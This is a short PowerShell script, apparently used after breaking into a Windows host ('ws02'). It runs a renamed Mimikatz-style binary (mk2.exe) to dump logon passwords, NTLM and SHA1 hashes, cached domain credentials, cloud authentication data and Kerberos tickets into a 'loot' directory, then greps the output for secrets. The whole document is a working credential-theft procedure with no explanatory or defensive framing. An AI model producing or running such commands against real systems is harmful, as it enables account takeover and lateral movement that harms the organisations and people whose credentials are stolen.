$ErrorActionPreference='Continue'
$M='C:\Temp\loot\ws02\mimi'; New-Item -ItemType Directory -Force $M|Out-Null
& C:\Temp\mk2.exe "privilege::debug" "sekurlsa::logonpasswords" "exit" 2>&1 | Out-File -Encoding utf8 "$M\logon.txt"
"LOGON_SZ=" + (Get-Item "$M\logon.txt").Length
& C:\Temp\mk2.exe "privilege::debug" "sekurlsa::cloudap" "exit" 2>&1 | Out-File -Encoding utf8 "$M\cloudap.txt"
"CLOUD_SZ=" + (Get-Item "$M\cloudap.txt").Length
& C:\Temp\mk2.exe "privilege::debug" "lsadump::cache" "exit" 2>&1 | Out-File -Encoding utf8 "$M\cache.txt"
"CACHE_SZ=" + (Get-Item "$M\cache.txt").Length
& C:\Temp\mk2.exe "privilege::debug" "sekurlsa::tickets /export" "exit" 2>&1 | Out-File -Encoding utf8 "$M\tickets.txt"
"TICK_SZ=" + (Get-Item "$M\tickets.txt").Length
"=== LOGON"; (Get-Content "$M\logon.txt" | Select-String 'Authentication Id|User Name|Domain|NTLM|Password|SHA1|DPAPI') | % { $_.Line } | Select -First 100
"=== CACHE"; (Get-Content "$M\cache.txt" | Select-String 'mscache|Domain|User|Hash') | % { $_.Line } | Select -First 40
"=== TICKETS"; Get-ChildItem C:\Temp -Filter '*.kirbi' -EA 0 | % { "$($_.Length)|$($_.Name)" }
